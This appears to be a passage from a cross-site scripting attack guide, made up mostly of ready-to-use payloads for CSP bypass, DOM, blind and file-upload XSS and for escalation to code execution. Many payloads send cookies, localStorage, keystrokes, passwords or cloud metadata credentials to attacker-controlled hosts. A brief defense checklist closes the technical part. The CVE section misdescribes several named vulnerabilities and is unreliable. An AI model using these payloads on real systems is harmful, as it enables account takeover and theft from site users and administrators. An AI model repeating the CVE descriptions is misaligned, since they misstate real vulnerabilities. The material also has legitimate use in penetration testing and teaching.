Content Security Policy is the primary XSS mitigation. Understanding how to bypass misconfigurations is essential for security assessments. Use [CSP Evaluator](https://csp-evaluator.withgoogle.com/) to check CSP strength.

### unsafe-inline Present

If `script-src` includes `'unsafe-inline'`, CSP provides no XSS protection:

```html
<!-- CSP: script-src 'self' 'unsafe-inline' -->
<!-- This means ALL inline scripts execute -->
<script>alert(1)</script>
<img src=x onerror=alert(1)>
```

This is the most common CSP misconfiguration. Any payload that injects `<script>` or event handlers will work.

### script-src 'self' Only

When only same-origin scripts are allowed:

```html
<!-- JSONP endpoint bypass — if app has any JSONP endpoint -->
<!-- CSP: script-src 'self' -->
<!-- App has: /api/data?callback=FUNCTION_NAME -->
<script src="/api/data?callback=alert(1)//"></script>
<!-- The JSONP response is: alert(1)//({"data":"..."}) -->
<!-- alert(1) executes! -->

<!-- If file upload allowed — upload .js file to same origin -->
<script src="/uploads/evil.js"></script>

<!-- Inline script via DOM (often works when 'unsafe-eval' or 'nonce' is present) -->
<!-- DOM-based XSS bypasses CSP if sink is in inline allowed code -->

<!-- If 'strict-dynamic' is absent and JSONP endpoints exist, the attack works -->

<!-- Example JSONP endpoints often found in the wild: -->
/api/users?callback=alert
/search?jsoncallback=alert
/service?cb=alert
```

### Whitelisted CDN Domains

If CSP allows loading from CDNs that serve user-controllable or library content:

```html
<!-- CSP: script-src https://cdnjs.cloudflare.com -->
<!-- AngularJS from CDN — allows angular template injection -->
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.8.3/angular.min.js"></script>
<div ng-app>{{constructor.constructor('alert(1)')()}}</div>

<!-- CSP: script-src https://cdn.jsdelivr.net -->
<!-- Load AngularJS -->
<script src="https://cdn.jsdelivr.net/npm/angular@1.8.3/angular.min.js"></script>
<div ng-app ng-csp>{{$eval.constructor('alert(1)')()}}</div>

<!-- CSP: script-src https://ajax.googleapis.com -->
<!-- Angular + JSONP -->
<script src="https://ajax.googleapis.com/ajax/libs/angularjs/1.8.2/angular.min.js"></script>

<!-- jQuery with JSONP from CDN (if endpoint exists) -->
<!-- CSP: script-src https://code.jquery.com 'unsafe-eval' -->
<script src="https://code.jquery.com/jquery-3.7.1.min.js"></script>
<script>$.getScript('/api/data?callback=alert(1)//')</script>

<!-- CSP with wildcard subdomain -->
<!-- CSP: script-src *.example.com -->
<!-- If attacker controls attacker.example.com: -->
<script src="//attacker.example.com/xss.js"></script>
```

### base-uri Missing

If `base-uri` directive is absent from CSP, inject a `<base>` tag to redirect relative script loads:

```html
<!-- CSP: script-src 'nonce-RANDOM123' -->
<!-- Page has: <script nonce="RANDOM123" src="/static/app.js"></script> -->

<!-- If you can inject before the script tag: -->
<base href="https://attacker.com/">
<!-- Now /static/app.js loads from https://attacker.com/static/app.js -->
<!-- Host attacker.com/static/app.js with your payload! -->

<!-- Works because base-uri is not set, so <base> tag is allowed -->
```

### Via Dangling Markup

When you cannot execute scripts but can inject HTML (e.g., strict CSP blocks all scripts), dangling markup exfiltrates data:

```html
<!-- Exfiltrate CSRF tokens, secrets in the page -->
<!-- Inject: -->
<img src="https://attacker.com/?
<!-- The src URL is left open. HTML parser reads until it finds a quote -->
<!-- The page content (including tokens) is sent as part of the URL path -->

<!-- More targeted: -->
<form action="https://attacker.com/collect">
<input name=csrf value="
<!-- Targets the next attribute value containing a CSRF token -->

<!-- The browser will try to load the image, sending everything up to the next " as the URL -->
<!-- This leaks page content character by character to attacker -->
```

### Nonce-based CSP

When CSP uses `'nonce-XXXX'` to allow specific inline scripts:

```html
<!-- If nonce is predictable (sequential, time-based) — guess it -->

<!-- If nonce is in HTML you can read (e.g., via CORS, XHR to same origin) -->
<!-- First read page, extract nonce, then inject script with that nonce -->
<!-- This requires existing XSS or other read primitive -->

<!-- DOM clobbering to affect nonce detection -->
<!-- If app reads: let nonce = document.querySelector('meta[name=csp-nonce]').content -->
<!-- Clobber it: <meta name=csp-nonce content="your-nonce"> ... if nonce is reused -->

<!-- 'strict-dynamic' + nonce: if you can inject into a script that has a nonce -->
<!-- That script can create new script elements — they inherit trust -->
document.createElement('script') + s.src = 'attacker.com'
<!-- But only works FROM within a nonced script -->

<!-- If the nonce is reflected in the HTML you control (unusual, but happens) -->
<!-- E.g., error page reflects the nonce from the previous request's CSP header -->
<script nonce="EXTRACTED_NONCE">alert(1)</script>
```

---

## 🕵️ DOM-Based XSS

DOM XSS occurs entirely client-side. The server never sees the payload. This makes it invisible to server-side WAFs, logs, and IDS unless they inspect JavaScript execution.

### Common Sources

Sources are places where attacker-controlled data enters the JavaScript execution environment:

| Source | Description | Example |
|--------|-------------|---------|
| `location.href` | Full URL including hash | `window.location.href` |
| `location.search` | Query string (`?key=value`) | `location.search.split('=')[1]` |
| `location.hash` | Fragment (`#value`) | `location.hash.slice(1)` |
| `location.pathname` | URL path | `/page/INJECT/more` |
| `document.referrer` | HTTP Referer header | `document.referrer` |
| `document.cookie` | Cookie values | Cookie manipulation |
| `window.name` | Cross-origin persistent | Set in attacker page, read in target |
| `postMessage` | Cross-window messaging | Missing origin check |
| `localStorage` | Browser storage | Stored value later used in DOM |
| `sessionStorage` | Session storage | Same as localStorage |
| `XMLHttpRequest.responseText` | AJAX response | If response contains user data |
| `fetch().then(r=>r.text())` | Fetch response | Same |
| `WebSocket data` | WS message | Unsanitized WebSocket message |

### Common Sinks

Sinks are dangerous functions/properties that interpret data as code or HTML:

| Sink | Type | Danger |
|------|------|--------|
| `innerHTML` | HTML | Parses and renders HTML, executes event handlers |
| `outerHTML` | HTML | Same as innerHTML |
| `insertAdjacentHTML` | HTML | Inserts raw HTML |
| `document.write()` | HTML | Writes raw HTML to document |
| `document.writeln()` | HTML | Same + newline |
| `eval()` | JS | Evaluates string as JavaScript |
| `Function()` | JS | Creates and executes function from string |
| `setTimeout(string)` | JS | Evaluates string after delay |
| `setInterval(string)` | JS | Evaluates string repeatedly |
| `setImmediate(string)` | JS | IE-specific eval |
| `execScript()` | JS | IE-specific eval |
| `location.href = ...` | URL | Sets location — `javascript:` danger |
| `location.assign()` | URL | Navigation — `javascript:` danger |
| `location.replace()` | URL | Navigation — `javascript:` danger |
| `element.src` | URL | Script/iframe src |
| `jQuery.html()` | HTML | jQuery innerHTML wrapper |
| `jQuery.append()` | HTML | Appends HTML string |
| `jQuery.prepend()` | HTML | Prepends HTML string |
| `jQuery.after()` | HTML | Inserts HTML after element |
| `jQuery.before()` | HTML | Inserts HTML before element |
| `jQuery.$()` | HTML | `$(htmlString)` creates elements |
| `element.outerHTML` | HTML | Replaces element with HTML |
| `Range.createContextualFragment()` | HTML | Creates DOM fragment from HTML |

### DOM XSS Payloads

```javascript
// For innerHTML / outerHTML sinks:
// Payload goes into hash: https://victim.com/page#PAYLOAD

// If: document.getElementById('x').innerHTML = location.hash.slice(1)
#<img src=x onerror=alert(1)>
#<svg onload=alert(1)>
// Note: <script> via innerHTML does NOT execute — use event handlers instead

// For document.write() sinks:
// document.write(location.search) or document.write(location.hash)
#<script>alert(1)</script>
// document.write DOES execute scripts

// For eval() / setTimeout(string) sinks:
// eval(location.hash.slice(1))
#alert(1)
#};alert(1);//
#'+alert(1)+'

// For location.href sinks:
// location.href = 'https://victim.com/' + location.hash.slice(1)
// ↑ Usually safe (sets URL). But if it's used differently:
// location = location.hash.slice(1)
#javascript:alert(1)

// For jQuery $() sink:
// $(location.hash)
#<img src=x onerror=alert(1)>

// postMessage DOM XSS (missing origin check):
// window.addEventListener('message', function(e) {
//   document.getElementById('out').innerHTML = e.data;
// });
// Attacker page:
// <iframe src="https://victim.com/page" id="f"></iframe>
// document.getElementById('f').contentWindow.postMessage('<img src=x onerror=alert(1)>', '*')

// window.name DOM XSS:
// target page: document.write(window.name)
// Attacker page sets name before navigating:
// <script>window.name='<script>alert(1)<\/script>';location='https://victim.com/page'</script>

// document.referrer source:
// Attacker page links to victim with referrer containing payload
// Victim page: document.write(document.referrer)
```

### AngularJS Template Injection

AngularJS sandboxing was defeated across multiple versions. If the app uses AngularJS and has `ng-app`:

```javascript
// Basic (all versions up to 1.5.x before sandbox hardening)
{{constructor.constructor('alert(1)')()}}

// AngularJS < 1.6 (before sandbox removed)
{{$on.constructor('alert(1)')()}}

// Via filter
{{'a'.constructor.prototype.charAt=[].join;$eval('x=alert(1)')}}

// AngularJS 1.6+ (sandbox removed, but CSP bypass via template)
{{[].pop.constructor('alert(1)')()}}

// ng-include for SSRF/file read
<div ng-include="'https://attacker.com/evil.js'"></div>

// ng-src / ng-href
<div ng-app><a ng-href="javascript:alert(1)">click</a></div>

// Filter injection
{{x = {'y':''.constructor.prototype}; x['y'].charAt=[].join;$eval('x=alert(1)');}}

// Version detection:
// <script src="/angular.min.js"></script> — check version in file
// angular.version.full
```

---

## 👁️ Blind XSS

Blind XSS fires in a different context than where the payload is injected — typically admin panels, internal dashboards, log viewers, CRM systems, or support ticket systems.

### What is Blind XSS

Unlike reflected or stored XSS where you see the execution immediately, blind XSS payloads:

- Are stored and may execute hours or days later
- Execute in a browser/context you cannot directly observe
- Require a callback mechanism to confirm execution
- Provide information about the admin environment (cookies, screenshot, keystrokes)

**Common injection points:**

- Contact forms / support ticket submission
- User registration fields (first name, last name, username)
- Profile bios, descriptions, "about me" fields  
- Feedback / bug report forms
- Order notes / shipping instructions
- Chat messages in customer support widgets
- HTTP headers (User-Agent, Referer, X-Forwarded-For) logged by admin tools
- File names on upload
- Log files viewed in a web interface
- Error messages that appear in admin error dashboards

### Blind XSS Payloads

```html
<!-- Load external script — most reliable -->
<script src="https://YOUR_XSSHUNTER_SERVER.xss.ht"></script>
<script src="//YOUR_SERVER/x.js?p=blind"></script>

<!-- Various tag-based loaders in case script is filtered -->
<img src=x onerror="var s=document.createElement('script');s.src='//YOUR_SERVER/x.js';document.head.appendChild(s)">

<svg onload="fetch('//YOUR_SERVER/?c='+btoa(document.cookie))">

<!-- Self-contained payload that sends cookies immediately -->
<script>fetch('https://YOUR_SERVER/collect?c='+encodeURIComponent(document.cookie)+'&u='+encodeURIComponent(location.href))</script>

<!-- With screenshot using html2canvas -->
<script>
var s=document.createElement('script');
s.src='https://html2canvas.hertzen.com/dist/html2canvas.min.js';
s.onload=function(){
  html2canvas(document.body).then(function(canvas){
    fetch('https://YOUR_SERVER/screenshot',{
      method:'POST',
      body:canvas.toDataURL()
    });
  });
};
document.head.appendChild(s);
</script>

<!-- KeyLogger payload -->
<script>
var keys='';
document.addEventListener('keypress',function(e){
  keys+=e.key;
  if(keys.length>20){
    fetch('https://YOUR_SERVER/keys?k='+btoa(keys));
    keys='';
  }
});
</script>

<!-- Complete blind XSS info gathering script -->
<script>
(function(){
  var data = {
    cookies: document.cookie,
    url: location.href,
    title: document.title,
    referrer: document.referrer,
    userAgent: navigator.userAgent,
    localStorage: JSON.stringify(localStorage),
    sessionStorage: JSON.stringify(sessionStorage)
  };
  fetch('https://YOUR_SERVER/blind', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify(data)
  });
})();
</script>

<!-- Payload in User-Agent header (for logging systems) -->
<!-- Send request with: -->
User-Agent: <script src=//YOUR_SERVER/x.js></script>

<!-- Payload in Referer header -->
Referer: https://attacker.com/"><script src=//YOUR_SERVER/x.js></script>

<!-- Payload in X-Forwarded-For (admin may see real IP in log viewer) -->
X-Forwarded-For: 1.1.1.1"><script src=//YOUR_SERVER/x.js></script>
```

### Platforms for Blind XSS

| Platform | Description | URL |
|----------|-------------|-----|
| **XSS Hunter** | The gold standard for blind XSS. Captures cookies, DOM, screenshot, HTTP headers | https://xsshunter.trufflesecurity.com |
| **CanaryTokens** | Alerting when your token is hit | https://canarytokens.org |
| **Interactsh** | Open-source OOB interaction server | https://github.com/projectdiscovery/interactsh |
| **Burp Collaborator** | Enterprise blind XSS + SSRF detection | Burp Suite Pro |
| **ezXSS** | Self-hosted blind XSS platform | https://github.com/ssl/ezXSS |

### Exfiltration Payloads

```javascript
// Cookie theft
fetch('https://attacker.com/?c='+document.cookie)

// Cookie + URL context
fetch('https://attacker.com/x?c='+btoa(document.cookie)+'&u='+btoa(location.href))

// Full page source exfiltration
fetch('https://attacker.com/src', {method:'POST', body:document.documentElement.outerHTML})

// LocalStorage dump
var ls={};for(var i=0;i<localStorage.length;i++){var k=localStorage.key(i);ls[k]=localStorage.getItem(k);}
fetch('https://attacker.com/ls',{method:'POST',body:JSON.stringify(ls)})

// Form credential harvesting
document.querySelectorAll('input[type=password]').forEach(function(el){
  el.addEventListener('change',function(){
    fetch('https://attacker.com/?p='+btoa(el.value));
  });
});

// BeaconAPI (persists even on page unload)
navigator.sendBeacon('https://attacker.com/', new Blob([document.cookie],{type:'text/plain'}))

// iframe the admin panel and exfiltrate its content
var f = document.createElement('iframe');
f.src = '/admin/users';
f.onload = function() {
  fetch('https://attacker.com/admin', {method:'POST', body: f.contentDocument.body.innerHTML});
};
document.body.appendChild(f);
```

---

## 🧬 XSS Polyglots

Polyglots are XSS payloads designed to work across multiple injection contexts simultaneously. See the full collection at [`payloads/polyglots.md`](payloads/polyglots.md).

### Top Polyglots

```javascript
// 1. The "Jackmasa" Polyglot — works in HTML, attribute, JS string, and URL contexts
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e

// 2. The Classic Multicontext Polyglot
'">><marquee><img src=x onerror=confirm(1)></marquee>"></plaintext\></|\><plaintext/onmouseover=prompt(1)><Script>prompt(1)</Script>@gmail.com<isindex formaction=javascript:alert(/XSS/) type=submit>'-->"></script><svg><script>alert(1)</script></svg><!--

// 3. Short Polyglot — attribute, HTML, and JS string
"><script>alert(1)</script><"

// 4. HTML/Attribute/JS string triple-context
";alert(1)//";--></Script><ScRiPt>alert(1);</ScRiPt><Img Src=X OnErRoR=alert(1)><Base Href=//x55.is/

// 5. The WAF-aware Polyglot
<svg/onload=location=`javas`+`cript:ale`+`rt\`1\``>

// 6. Self-contained polyglot with encoding layers
%22%3E%3Csvg/onload=alert(1)%3E%22

// 7. Polyglot targeting template + HTML + JS contexts
{{1+1}}<script>alert(1)</script>{{constructor.constructor('alert(1)')()}}

// 8. Polyglot for textarea/title/style context breaks
</textarea></title></style><script>alert(1)</script>

// 9. Polyglot that works in JSON, HTML attribute, and JS
\u003cscript\u003ealert(1)\u003c/script\u003e
```

---

## 📦 XSS via File Upload

File upload functionality is a rich attack surface for stored XSS, especially when uploaded files are served from the same origin.

### SVG File Upload

SVG files are XML that supports embedded JavaScript and is rendered as HTML in browsers:

```xml
<!-- Save as evil.svg and upload -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">
  <circle cx="50" cy="50" r="40" fill="red"/>
  <text x="10" y="60">Malicious SVG</text>
</svg>

<!-- SVG with embedded script -->
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script type="text/javascript">
    alert(document.cookie);
  </script>
</svg>

<!-- SVG using CDATA to embed JS -->
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script><![CDATA[
    fetch('https://attacker.com/?c=' + document.cookie)
  ]]></script>
</svg>

<!-- Attack conditions: -->
<!-- 1. Server accepts SVG upload (check MIME type validation) -->
<!-- 2. SVG is served from same origin (not a CDN with different origin) -->
<!-- 3. File is served with Content-Type: image/svg+xml (not text/plain) -->
<!-- 4. No Content-Disposition: attachment header -->
```

### HTML File Upload

If the application allows `.html` or `.htm` file uploads:

```html
<!-- evil.html -->
<!DOCTYPE html>
<html>
<body onload="
  fetch('https://attacker.com/cookie?c='+document.cookie);
">
  <h1>Legitimate looking content</h1>
  <script>
    // Full origin access since this is served from victim domain
    document.cookie; // readable
    localStorage; // readable
    // Can make same-origin requests
    fetch('/api/admin/users').then(r=>r.json()).then(d=>
      fetch('https://attacker.com/exfil',{method:'POST',body:JSON.stringify(d)})
    );
  </script>
</body>
</html>
```

### XML File Upload

DOCX, XLSX, ODT — these are ZIP files containing XML:

```xml
<!-- Insert XSS payload in XML content that gets rendered -->
<!-- In a DOCX word/document.xml: -->
<w:t><script xmlns="http://www.w3.org/1999/xhtml">alert(1)</script></w:t>

<!-- If the application renders the document content as HTML -->
<!-- (e.g., a document preview feature), the script executes -->

<!-- XXE can be chained with XSS: -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
<!-- If the XXE output is reflected in an HTML page without encoding -->
```

### Other File Types

```
<!-- Content-Type confusion — upload "image.jpg" with HTML content -->
<!-- Some servers serve Content-Type based on file content (magic bytes), -->
<!-- others based on extension. If extension-based + same-origin: -->

File: avatar.jpg
Content: <script>alert(1)</script>
<!-- If served as text/html despite .jpg extension → XSS -->

<!-- PDF XSS (rendered in browser PDF viewer) -->
<!-- Adobe Reader had many JS execution bugs via PDF -->
<!-- Modern Chrome PDF viewer is sandboxed but other viewers may not be -->

<!-- .xhtml file -->
<!-- XHTML is parsed as XML and inline scripts execute -->
<!-- Upload evil.xhtml with <script> tags -->
```

---

## 🔗 XSS in HTTP Headers

HTTP headers that are logged and displayed in admin panels, or reflected in responses, can carry XSS payloads:

### User-Agent

```
User-Agent: <script>alert(1)</script>
User-Agent: <img src=x onerror=alert(1)>
User-Agent: "><script>alert(1)</script>
User-Agent: Mozilla/5.0 <script src=//attacker.com/x.js></script>
```

**Where it fires:** Analytics dashboards, server logs viewed in web UI, CRM systems, error tracking platforms (Sentry, Bugsnag if they don't sanitize), support ticket systems.

### Referer Header

```
Referer: https://attacker.com/"><img src=x onerror=alert(1)>
Referer: https://attacker.com/<script>alert(1)</script>
Referer: "><script>alert(1)</script>
```

### X-Forwarded-For

```
X-Forwarded-For: <script>alert(1)</script>
X-Forwarded-For: 1.1.1.1, <script>alert(1)</script>
X-Forwarded-For: "><img src=x onerror=alert(1)>
```

**Where it fires:** Admin panels showing user IPs, Nginx/Apache log viewers, fraud detection dashboards, geographic analytics.

### Cookie Header

```
Cookie: session=abc; trackingId=<script>alert(1)</script>
Cookie: name="><script>alert(1)</script>; other=value
```

### Accept-Language / Accept-Encoding

```
Accept-Language: <script>alert(1)</script>
Accept: text/html,<script>alert(1)</script>
```

### Custom Headers

```
X-Custom-Header: <img src=x onerror=alert(1)>
X-Original-URL: "><script>alert(1)</script>
X-Rewrite-URL: <script>alert(1)</script>
```

---

## 🔄 XSS to RCE

In specific environments, XSS can escalate to Remote Code Execution:

### Electron Applications

Electron apps run a Chromium browser with Node.js integration. XSS in an Electron app can access the Node.js `require()` function:

```javascript
// If nodeIntegration is enabled (Electron < 5 default, or misconfigured newer apps):

// Execute OS commands
require('child_process').exec('calc.exe')  // Windows
require('child_process').exec('open /Applications/Calculator.app')  // macOS

// Read files
require('fs').readFileSync('/etc/passwd', 'utf8')

// Write files
require('fs').writeFileSync('/tmp/pwned', 'hacked')

// Spawn shell
var shell = require('child_process').spawn('/bin/bash', ['-i']);

// Common Electron XSS targets:
// - Desktop chat apps (WhatsApp Desktop had CVE-2019-18426)
// - Email clients (Mailspring, Thunderbird with HTML rendering)
// - Note-taking apps (Notable, Simplenote)
// - IDE plugins that render HTML
// - Internal company apps built on Electron

// Check if nodeIntegration is on:
typeof require !== 'undefined' && typeof require('fs') !== 'undefined'
```

### XSS to SSRF

```javascript
// Use XSS to make the victim's browser perform SSRF to internal services
// The browser is inside the internal network — it can reach 10.x.x.x, 192.168.x.x

// Internal service discovery
fetch('http://169.254.169.254/latest/meta-data/')  // AWS metadata
  .then(r=>r.text()).then(d=>fetch('https://attacker.com/?d='+btoa(d)))

// Internal port scan
for(var port=80; port<=9000; port++) {
  (function(p){
    var img = new Image();
    img.onload = function(){ fetch('https://attacker.com/?open='+p); };
    img.onerror = function(){ /* closed */ };
    img.src = 'http://192.168.1.1:'+p+'/';
  })(port);
}

// Read cloud metadata
fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/')
  .then(r=>r.text())
  .then(role => fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/'+role))
  .then(r=>r.json())
  .then(creds => fetch('https://attacker.com/',{method:'POST',body:JSON.stringify(creds)}))
```

### nw.js (Node-WebKit)

```javascript
// Similar to Electron, nw.js apps have Node.js integration
// Check: typeof nw !== 'undefined'
nw.Shell.openExternal('calc.exe')
require('child_process').exec('id', function(e,o){alert(o)})
```

---

## ⚡ Advanced Techniques

### mXSS (Mutation XSS)

Mutation XSS exploits differences between the HTML serializer and the HTML parser. A string that looks safe after sanitization becomes dangerous after the browser re-parses it.

```html
<!-- Classic mXSS: innerHTML round-trip mutation -->
<!-- Sanitizer sees: <listing><img title="</listing><img src=x onerror=alert(1)>"> -->
<!-- Sanitizer thinks the </listing> is inside a title attribute — safe -->
<!-- But browser parser re-interprets it and the onerror fires -->

<!-- The DOMPurify bypass (CVE-2020-26870 style — fixed, educational): -->
<!-- Some versions of DOMPurify were bypassed via mXSS -->
<!-- Payload that serialized to unsafe HTML after sanitization: -->
<svg><p><style><g title="</style><img src=x onerror=alert(1)>">

<!-- namespace confusion mXSS -->
<math><mi//xlink:href="data:x,<script>alert(1)</script>">

<!-- template/noscript context: -->
<!-- Sanitizer processes in "non-scripting" mode (noscript is ignored) -->
<!-- Browser processes in "scripting" mode (noscript children render) -->
<noscript><p title="</noscript><img src=x onerror=alert(1)">

<!-- How to test for mXSS: -->
<!-- 1. Sanitize with DOMPurify.sanitize(payload) -->
<!-- 2. Set innerHTML to the sanitized output -->
<!-- 3. Serialize: element.innerHTML -->
<!-- 4. If serialized output differs from sanitized input — mXSS potential -->
```

### DOM Clobbering

DOM Clobbering uses HTML elements with specific `id` or `name` attributes to overwrite JavaScript globals:

```html
<!-- The Problem: JavaScript reads window.x or document.x -->
<!-- DOM elements with id= are accessible via window.elementId -->

<!-- Clobber window.x with an anchor element -->
<a id="x" href="javascript:alert(1)">

<!-- Now in JS: window.x.toString() might return "javascript:alert(1)" -->
<!-- If code does: location = window.x; — XSS! -->

<!-- Clobber document.getElementById() behavior -->
<img id="getElementById" src=1>
<!-- Now document.getElementById is the img element, not the function -->

<!-- Clobber form elements -->
<form id="config">
  <input name="debug" value="true">
  <input name="apiEndpoint" value="//attacker.com">
</form>
<!-- If code reads: document.config.apiEndpoint.value — attacker controlled -->

<!-- HTMLCollection access: multiple elements with same name -->
<img name="x"><img name="x">
<!-- document.getElementsByName('x') works as expected, BUT: -->
<!-- window.x returns the HTMLCollection if two elements have same id/name -->

<!-- Clobber global variables using <object> -->
<object id="x" data="javascript:alert(1)">
<!-- If code does: (new Function(x))() — RCE equivalent -->

<!-- Practical DOM Clobbering chain: -->
<!-- Application code: -->
<!-- if (!window.isLoggedIn) { window.isLoggedIn = false; } -->
<!-- if (window.isLoggedIn) { loadAdminPanel(); } -->
<!-- Inject: <img id="isLoggedIn"> -->
<!-- window.isLoggedIn is now an HTMLImageElement (truthy!) → loadAdminPanel() called -->
```

### Prototype Pollution to XSS

Prototype pollution sets properties on `Object.prototype`, affecting all objects. When combined with a gadget that reads from prototype chain into a sink:

```javascript
// Prototype pollution vulnerability:
// (Somewhere in the app, user-controlled keys are set on objects)
// e.g., merge(obj, userInput) where userInput = {"__proto__":{"polluted":"payload"}}

// After pollution: ({}).polluted === "payload"

// Gadget chains that lead to XSS:

// Gadget 1: innerHTML assignment
// Code: element.innerHTML = options.template || defaultTemplate;
// Pollute: __proto__.template = "<img src=x onerror=alert(1)>"
// Now: ({}).template === "<img src=x onerror=alert(1)>"

// Gadget 2: jQuery.parseHTML
// jQuery internals read from prototype for some operations
// $.parseHTML('<img>', {context: polluted_context})

// Gadget 3: Angular template
// AngularJS reads from prototype for scope variables

// Gadget 4: Lodash / deepmerge vulnerabilities
// Input:  {"__proto__": {"innerHTML": "<img src=x onerror=alert(1)>"}}
// If this sets document.__proto__.innerHTML → all elements affected

// Finding gadgets: look for:
// - sink(obj[key]) where obj might have polluted properties
// - typeof checks that don't exist before reading from inherited

// Testing for prototype pollution:
// Open browser console, try:
Object.prototype.foo = 'polluted';
// Then check if ({}).foo === 'polluted'
// If yes, look for gadgets in loaded libraries

// Tools: ppfuzz, server-side prototype pollution scanner
```

### CSTI (Client-Side Template Injection)

Client-Side Template Injection exploits JavaScript template engines:

```javascript
// AngularJS — see DOM XSS section above

// Vue.js 2.x
// If user input is interpolated in template:
// <div>{{ userInput }}</div>
// Payload: {{constructor.constructor('alert(1)')()}}
// Works in v-bind and {{ }} template expressions

// Vue.js 3.x (more restricted, but still possible):
// Via custom directives with user-controlled binding expressions

// React — React's JSX is compiled and generally safe
// But dangerous patterns:
// dangerouslySetInnerHTML={{ __html: userInput }} → XSS
// <div ref={(el) => el.innerHTML = userInput} /> → XSS
// eval(userInput) in components
// Passing URL props without validation: <a href={userInput}> → javascript: XSS

// Handlebars
// Triple braces bypass HTML encoding: {{{userInput}}}
// Payload: <script>alert(1)</script>

// Mustache
// Same: {{{userInput}}} bypasses encoding

// Pug/Jade (Node.js SSR but rendered client-side in some configs)
// != operator skips escaping: p!= userInput
// Payload: <script>alert(1)</script>

// Testing CSTI:
// Payload: {{7*7}} → check if 49 appears in output
// If yes, template injection confirmed — then escalate to JS execution
```

---

## 🛡️ Defense

### Developer Checklist

**Output Encoding (Most Important):**
- Use `textContent` instead of `innerHTML` when inserting user data into the DOM
- Use framework-provided safe methods (React's JSX auto-encodes, Angular's `{{ }}` auto-encodes)
- On server side, HTML-encode all user input before inserting into HTML: `&amp;`, `&lt;`, `&gt;`, `&quot;`, `&#x27;`
- URL-encode user input placed in `href`, `src`, or action attributes
- JavaScript-encode user input placed inside `<script>` blocks

**Content Security Policy:**
```
Content-Security-Policy: default-src 'self'; 
  script-src 'self' 'nonce-{RANDOM}'; 
  style-src 'self' 'nonce-{RANDOM}'; 
  object-src 'none'; 
  base-uri 'self'; 
  frame-ancestors 'self';
```

**Cookie Protection:**
```
Set-Cookie: session=TOKEN; HttpOnly; Secure; SameSite=Strict
```
- `HttpOnly` — prevents JavaScript from reading the cookie
- `Secure` — only sent over HTTPS
- `SameSite=Strict` — prevents CSRF and reduces cookie theft utility

**Trusted Types (Modern Browsers):**
```
Content-Security-Policy: require-trusted-types-for 'script'; trusted-types default
```
```javascript
// Force all DOM sinks to use Trusted Types — compile-time XSS prevention
const policy = trustedTypes.createPolicy('default', {
  createHTML: (str) => DOMPurify.sanitize(str),
  createScriptURL: (str) => { /* validate URL */ return str; }
});
element.innerHTML = policy.createHTML(userInput); // Safe
```

**Sanitization Libraries:**
- **DOMPurify** — the gold standard client-side HTML sanitizer
```javascript
import DOMPurify from 'dompurify';
element.innerHTML = DOMPurify.sanitize(userInput);
```

**Security Headers:**
```
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Referrer-Policy: strict-origin-when-cross-origin
```

**Additional Mitigations:**
- Validate content type of uploaded files on server-side (magic bytes, not just extension)
- Serve user-uploaded files from a separate origin (files.example.com)
- Use `sandbox` attribute on iframes: `<iframe sandbox="allow-scripts">`
- Implement WAF as defense-in-depth (not as primary control)
- Regular security testing: SAST, DAST, and manual pentesting
- Subresource Integrity (SRI) for external scripts:
```html
<script src="https://cdn.example.com/lib.js" 
        integrity="sha384-..." 
        crossorigin="anonymous"></script>
```

---

## 🔍 Real-World CVEs

### CVE-2021-22911 — Rocket.Chat Stored XSS (Critical)

**Affected:** Rocket.Chat < 3.13.2  
**Type:** Stored XSS via SVG file upload in messages  
**CVSS:** 9.8 (Critical)  
**Payload:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="
  fetch('/api/v1/users.list',{headers:{'X-Auth-Token':localStorage['Meteor.loginToken'],'X-User-Id':localStorage['Meteor.userId']}})
  .then(r=>r.json())
  .then(d=>fetch('https://attacker.com/users',{method:'POST',body:JSON.stringify(d)}))
">XSS</svg>
```
**Impact:** Admin account takeover by sending the SVG in a chat message to an admin.  
**Reference:** https://hackerone.com/reports/1057429

---

### CVE-2022-24734 — MyBB Stored XSS (High)

**Affected:** MyBB < 1.8.30  
**Type:** Stored XSS in post formatting via `[color]` BBCode tag  
**CVSS:** 8.0 (High)  
**Payload:**
```
[color="]onmouseover=alert(document.cookie) a[/color]
```
**Impact:** Any forum member could post a thread that steals cookies from all viewers, including admins.  
**Reference:** MyBB Security Advisory 2022-02

---

### CVE-2023-25194 — Apache Kafka UI Stored XSS (High)

**Affected:** kafka-ui < 0.5.0  
**Type:** Stored XSS via Kafka topic/consumer group names  
**CVSS:** 8.8 (High)  
**Payload:** Create a Kafka topic named:
```
"><img src=x onerror=fetch('https://attacker.com/?c='+document.cookie)>
```
**Impact:** Anyone creating a Kafka topic with a malicious name could steal cookies from every admin who views the topics list.

---

### CVE-2023-3422 — Google Chrome Type Confusion (Critical)

**Affected:** Chrome < 114.0.5735.133  
**Type:** Type confusion in V8 JavaScript engine leading to full RCE  
**CVSS:** 8.8 (High)  
**Context:** Exploitation required visiting a malicious webpage. XSS in a web app combined with Chrome sandbox escape led to full OS code execution.  
**Impact:** Full system compromise via browser exploitation.

---

### CVE-2024-21887 — Ivanti Connect Secure XSS + RCE Chain

**Affected:** Ivanti Connect Secure, Policy Secure  
**Type:** Command injection chained with authenticated XSS  
**CVSS:** 9.1 (Critical)  
**Context:** The XSS was used as an entry point for CSRF attacks to trigger the command injection endpoint. Combination led to pre-auth RCE via injection chain.  
**Impact:** Nation-state threat actors (UNC5221) exploited this in the wild to deploy ZIPLINE and THINSPOOL malware.

---

